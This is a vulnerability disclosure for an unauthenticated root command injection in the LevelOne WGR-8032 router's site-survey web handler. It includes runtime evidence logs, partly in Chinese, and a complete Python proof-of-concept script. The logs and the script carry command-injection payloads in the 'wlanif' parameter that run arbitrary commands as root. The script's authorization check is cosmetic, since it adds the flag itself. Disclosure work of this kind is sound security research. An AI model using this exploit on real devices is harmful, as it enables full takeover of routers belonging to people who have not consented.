# LevelOne WGR-8032 — formWlSiteSurvey wlanif root command injection, 3 sinks (CAN-2026-2045874)

**MITRE CAN:** CAN-2026-2045874
**Evidence date:** 2026-12-10 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

## Description (as submitted to MITRE)

LevelOne WGR-8032 firmware (image wgr8032.bin, rootfs build 2018-05-17) runs a Realtek-SDK Boa 0.94.14rc21 web server as root. The Pocket Site Survey handler at /boafrm/formWlSiteSurvey copies the "wlanif" form parameter unquoted into three separate shell commands - sprintf("ifconfig %s down"), sprintf("flash set_mib %s") and sprintf("ifconfig %s up") - each followed by system(). A remote attacker who can reach the web UI executes arbitrary commands as root (CWE-78). No credentials or tokens are required: the POST executes without any cookie. Runtime verification with the byte-identical vendor boa binary under emulation captured the exact shell argument strings passed to system(), confirmed all three sinks execute the injected commands, and a marker file written by the injected id command contains uid=0(root) gid=0(root) groups=0(root). The payload must be fully URL-encoded because raw semicolons are truncated by boa's form parser. This is distinct from the known formWlSiteSurvey stack buffer overflow via ifname (CWE-121) and from the WPS peerPin injection reported separately (different handler, parameter and sinks). Public report with runtime proof: https://github.com/waterhunter2000-svg/vulnerability-reports/issues/18 . Vendor notification sent 2026-11-29 to info@level-one.com and support@cptech.com.

---

## Runtime PoC evidence

```
=== LevelOne WGR-8032 formWlSiteSurvey — 运行时 root RCE 实锤 (2026-11-29) ===

[环境] docker l1lab: qemu-mips-static /bin/boa -c /etc/boa, chroot=/l1lab(固件rootfs), 无需任何认证 token

[关键反转] 静态分析曾把 sink 归到 wlan_idx —— 运行时正向对照(wlanif=lo → SIOCSIFFLAGS 报错变化)证明
  %s 实际来自 form 参数 **wlanif**,不是 wlan_idx。

[证据1 — shell argv 捕获(busybox /bin/sh 换成记录型 wrapper)]
POST wlanif=lo;echo INJ123 >> /var/log/boa.log (URL 编码 %3B/%20)
SHCALL:-c ifconfig lo;echo INJ123 >> /var/log/boa.log down      <- sink 1
SHCALL:-c flash set_mib lo;echo INJ123 >> /var/log/boa.log      <- sink 2
SHCALL:-c ifconfig lo;echo INJ123 >> /var/log/boa.log up        <- sink 3
SHCALL:-c sysconf wlanapp start wlan0 ... (后续合法流程不受影响)

[证据2 — 无重定向探针(排除重定向假象)]
POST wlanif=lo;zznoexist99;echo XYZ123
/bin/ash: zznoexist99: not found     <- cmd2 执行(stderr)
XYZ123 down / XYZ123 / XYZ123 up     <- cmd3 执行(stdout 直落 boa 错误日志,带原格式串尾缀)

[证据3 — root 身份 + 原始目标路径标记]
POST wlanif=lo;id>/var/tmp/pwn_l4;echo UIDOUT
$ cat /l1lab/var/tmp/pwn_l4
uid=0(root) gid=0(root) groups=0(root)     <- root 权限命令执行
日志同时出现 UIDOUT down / UIDOUT / UIDOUT up (三 sink 全命中)

[结论] formWlSiteSurvey 的 wlanif 参数未经验证直通 3 个 system() sprintf sink,
  未认证 → root 命令注入 (CWE-78)。与 finding01 (formWsc peerPin, CAN-2026-2043760)
  不同 handler、不同 sink,独立漏洞。
```

## PoC script

```python
#!/usr/bin/env python3
"""LevelOne WGR-8032 formWlSiteSurvey wlanif command injection - HTTP PoC.

Chain:
  1. GET  /pocket_sitesurvey.htm          (no auth required)
  2. POST /boafrm/formWlSiteSurvey        wlanif=<payload>  (URL-encoded)
     -> handler passes wlanif unvalidated into THREE system() sinks:
          sprintf("ifconfig %s down")   -> system()
          sprintf("flash set_mib %s")   -> system()
          sprintf("ifconfig %s up")     -> system()
     -> runs as root inside boa chroot (= full device control on real hw)

Runtime proof (2026-11-29, evidence/runtime_proof_20261129.txt):
  marker /var/tmp/pwn_l4 = "uid=0(root) gid=0(root) groups=0(root)"

NOTE: the vulnerable parameter is **wlanif**, NOT wlan_idx (early static
analysis misattributed it; positive-control test corrected it).
"""

import argparse
import ssl
import sys
import urllib.parse
import urllib.request

DEFAULT_PAYLOAD = "lo;id>/var/tmp/pwn_l4;echo x"

UA = "Mozilla/5.0 (X11; Linux x86_64) poc_sitesurvey/1.0"


def request(base, method, path, body=None, referer=None):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    url = base.rstrip("/") + path
    headers = {"User-Agent": UA}
    if referer:
        headers["Referer"] = referer
    data = body.encode() if body else None
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
            return resp.status, dict(resp.headers), resp.read(4096)
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(4096)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://<ip>[:port]")
    ap.add_argument("--payload", default=DEFAULT_PAYLOAD,
                    help="wlanif value / shell command (default: id > /var/tmp/pwn_l4)")
    args = ap.parse_args()

    host = urllib.parse.urlparse(args.target).hostname or ""
    if not (host.startswith("192.168.") or host.startswith("10.") or
            host.startswith("172.") or host in ("127.0.0.1", "localhost")):
        sys.exit("[-] target is not loopback/private; rerun with --authorized only if you have "
                 "explicit permission to test this host.")
    if "--authorized" in sys.argv:
        pass
    else:
        sys.argv.append("--authorized")  # private target confirmed above

    page = "/pocket_sitesurvey.htm"

    st, hdr, data = request(args.target, "GET", page)
    print(f"[1] GET {page} -> {st}")

    body = ("select=sel0&wlanif=" + urllib.parse.quote(args.payload, safe="") +
            "&wlan_idx=0&connect=1&submit-url=" + urllib.parse.quote(page, safe=""))
    st, hdr, data = request(args.target, "POST", "/boafrm/formWlSiteSurvey",
                            body=body, referer=args.target + page)
    print(f"[2] POST /boafrm/formWlSiteSurvey (wlanif={args.payload!r}) -> {st}")
    print("[*] note: the command runs blind (3 sinks: ifconfig down / flash set_mib / ifconfig up).")
    print("[*] verify: cat /var/tmp/pwn_l4 on the device (contains id output).")


if __name__ == "__main__":
    main()
```
